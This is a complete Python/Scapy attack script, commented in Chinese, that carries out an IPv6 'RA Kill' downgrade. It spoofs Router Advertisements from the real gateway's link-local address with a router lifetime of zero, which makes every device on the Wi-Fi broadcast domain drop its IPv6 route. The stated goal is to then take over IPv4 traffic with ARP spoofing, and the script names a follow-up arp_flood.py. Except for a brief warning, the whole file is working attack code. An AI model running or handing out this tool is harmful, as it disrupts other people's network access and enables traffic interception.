#!/usr/bin/env python3
"""
IPv6 降级攻击（RA Kill）

原理:
  持续发送 routerlifetime=0 的路由器通告（RA）
  -> 设备认为「当前 IPv6 网关已失效」
  -> 删除 IPv6 默认路由
  -> 流量回退到 IPv4
  -> ARP 欺骗就能双向接管

与 NDP 欺骗的区别:
  NDP 欺骗 = 假装成网关（回程被 ND 防护挡住）
  RA Kill  = 告诉设备「没有网关」（不需要双向，因为没 IPv6 流量了）
  -> 更实用，因为降级后 IPv4 的 ARP 欺骗是成熟的

用法（管理员）:
  python ra_kill.py 60          # 运行 60 秒
  python ra_kill.py 60 --prefix # 同时携带前缀信息（L=0,A=0，不分配地址）

警告:
  RA 是广播的，会影响整个广播域（同 AP 下所有设备失去 IPv6）
  只在你自己控制的网络中使用

恢复:
  停止后设备会在收到真网关的下一个 RA 时恢复（通常 200-600 秒）
  或手动重连 WiFi 立即恢复
"""
import os
import re
import subprocess
import sys
import threading
import time

from scapy.all import (
    Ether, IPv6, ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr, ICMPv6NDOptPrefixInfo,
    sendp, sniff,
)
from scapy.arch.windows import get_windows_if_list

IFACE_NPF = None
MY_MAC = None
MY_LL = None
GW_LL = None      # 真网关 LL（RA 的源地址必须是它，才能让设备认为是"网关失效"）
PREFIX = None
WITH_PREFIX = False

running = {"v": True}
stats = {"ra": 0, "seen_gw_ra": 0, "err": ""}


def pick_wlan():
    for i in get_windows_if_list():
        d = i.get("description", "")
        if "WiFi" in d or "Wireless" in d:
            ips = i.get("ips", [])
            v4 = [x for x in ips if ":" not in x and not x.startswith("169.254")]
            v6 = [x for x in ips if ":" in x and x.lower().startswith("fe80")]
            if v4:
                return (f"\\Device\\NPF_{i['guid']}", d, i.get("mac", ""),
                        v4[0], v6[0].split("%")[0] if v6 else None)
    return None, None, None, None, None


def run_ps(cmd, timeout=12):
    try:
        o = subprocess.check_output(
            ["powershell", "-NoProfile", "-Command", cmd],
            timeout=timeout, stderr=subprocess.DEVNULL)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                return o.decode(enc).strip()
            except Exception:
                continue
    except Exception:
        pass
    return ""


def get_prefix():
    out = run_ps('Get-NetIPAddress -AddressFamily IPv6 -ErrorAction SilentlyContinue | '
                 'Where-Object { $_.IPAddress -match "^2408:" -or $_.IPAddress -match "^2409:" } | '
                 'Select-Object -First 1 -ExpandProperty IPAddress')
    for line in out.splitlines():
        line = line.strip()
        if ":" in line:
            parts = line.split(":")
            if len(parts) >= 4:
                return ":".join(parts[:4]) + "::"
    return None


def ra_kill_loop():
    """持续发送 routerlifetime=0 的 RA
    关键: 源 IPv6 必须是真网关的 LL 地址，设备才会认为"这个路由器失效了"
    """
    while running["v"]:
        try:
            # 源地址用真网关 LL（否则设备认为是新路由器，不影响原路由）
            src_ip = GW_LL if GW_LL else MY_LL

            pkt = Ether(src=MY_MAC, dst="33:33:00:00:00:01") / \
                  IPv6(src=src_ip, dst="ff02::1", hlim=255) / \
                  ICMPv6ND_RA(chlim=64, routerlifetime=0, prf=0, M=0, O=0) / \
                  ICMPv6NDOptSrcLLAddr(lladdr=MY_MAC)

            if WITH_PREFIX and PREFIX:
                try:
                    pkt = pkt / ICMPv6NDOptPrefixInfo(
                        prefixlen=64, prefix=PREFIX, L=0, A=0,
                        validlifetime=0, preferredlifetime=0)
                except Exception as e:
                    stats["err"] = "prefix: %s" % str(e)[:50]

            sendp(pkt, iface=IFACE_NPF, verbose=0)
            stats["ra"] += 1
        except Exception as e:
            stats["err"] = "RA: %s" % str(e)[:60]
        time.sleep(1.5)


def watch_gw_ra():
    """监听真网关的 RA，统计频率（用于判断压制是否成功）"""
    def handle(pkt):
        if not running["v"]:
            return
        try:
            if ICMPv6ND_RA in pkt:
                ra = pkt[ICMPv6ND_RA]
                esrc = (pkt[Ether].src or "").lower()
                # 不是我们发的（我们的是 routerlifetime=0）
                if esrc != (MY_MAC or "").lower():
                    stats["seen_gw_ra"] += 1
                    if ra.routerlifetime > 0:
                        stats["err"] = "真网关RA: lifetime=%d" % ra.routerlifetime
        except Exception:
            pass

    try:
        sniff(iface=IFACE_NPF, prn=handle, store=False,
              filter="icmp6 and ip6[40] == 134", timeout=3600)
    except Exception:
        pass


def check_ipv6_health():
    """检查本机 IPv6 是否还能通（间接反映广播域状态）"""
    try:
        o = subprocess.check_output(
            ["curl.exe", "-6", "-s", "-m", "5", "-o", "NUL", "-w", "%{http_code}",
             "http://ipv6.baidu.com"],
            timeout=8)
        return o.decode(errors="replace").strip()
    except Exception:
        return "000"


def main():
    global IFACE_NPF, MY_MAC, MY_LL, GW_LL, PREFIX, WITH_PREFIX

    dur = 60
    args = sys.argv[1:]
    i = 0
    while i < len(args):
        if args[i] == "--prefix":
            WITH_PREFIX = True
            i += 1
        elif args[i].isdigit():
            dur = int(args[i])
            i += 1
        else:
            i += 1

    iface, desc, mac, ipv4, ll = pick_wlan()
    if not iface:
        print("[X] 找不到 WLAN")
        return

    IFACE_NPF, MY_MAC, MY_LL = iface, mac, ll
    PREFIX = get_prefix()

    # 获取真网关 LL（这是 RA Kill 的关键）
    GW_LL = run_ps('(Get-NetRoute -DestinationPrefix "::/0" -ErrorAction SilentlyContinue | '
                   'Sort-Object RouteMetric | Select-Object -First 1).NextHop')
    GW_LL = GW_LL.splitlines()[0].strip().split("%")[0] if GW_LL else None

    print("=" * 76)
    print("  IPv6 降级攻击（RA Kill）")
    print("=" * 76)
    print("  网卡       %s" % desc)
    print("  本机 MAC   %s" % MY_MAC)
    print("  本机 IPv4  %s" % ipv4)
    print("  本机 LL    %s" % (MY_LL or "?"))
    print("  网关 LL    %s%s" % (GW_LL or "获取失败",
                                  "" if GW_LL else "  <-- 无网关LL则无效"))
    print("  RA 源地址  %s" % (GW_LL or MY_LL))
    print("  前缀       %s%s" % (PREFIX or "无",
                                  "（携带但 L=0 A=0）" if WITH_PREFIX else "（不携带）"))
    print("=" * 76)
    print("  [i] 每 1.5 秒发送 routerlifetime=0 的 RA，源=网关LL")
    print("  [i] 设备会认为「网关说：我失效了」→ 删除 IPv6 默认路由")
    print("  [!] RA 广播，同 AP 下所有设备失去 IPv6")
    print()

    if not MY_LL:
        print("[X] 无链路本地地址")
        return

    before = check_ipv6_health()
    print("  [基线] 本机 IPv6: %s" % before)
    print()

    threading.Thread(target=ra_kill_loop, daemon=True).start()
    threading.Thread(target=watch_gw_ra, daemon=True).start()

    t0 = time.time()
    last_check = 0
    while time.time() - t0 < dur:
        time.sleep(5)
        el = int(time.time() - t0)
        print("  [%03ds] RA发送=%d 真网关RA=%d%s" %
              (el, stats["ra"], stats["seen_gw_ra"],
               ("  " + stats["err"]) if stats["err"] else ""))

        if el - last_check >= 15:
            last_check = el
            h = check_ipv6_health()
            mark = "已断(降级成功)" if h == "000" else ("还通(" + h + ")")
            print("         IPv6: %s" % mark)

    running["v"] = False
    time.sleep(1)

    print()
    print("=" * 76)
    print("  RA 发送        %d" % stats["ra"])
    print("  真网关 RA       %d" % stats["seen_gw_ra"])
    print("=" * 76)
    print()
    print("  [恢复] 停止后设备会在收到真网关 RA 时自动恢复（200-600秒）")
    print("         立即恢复：手机重连 WiFi")
    print()
    print("  [下一步] IPv6 降级后，用 arp_flood.py 接管 IPv4:")


if __name__ == "__main__":
    main()
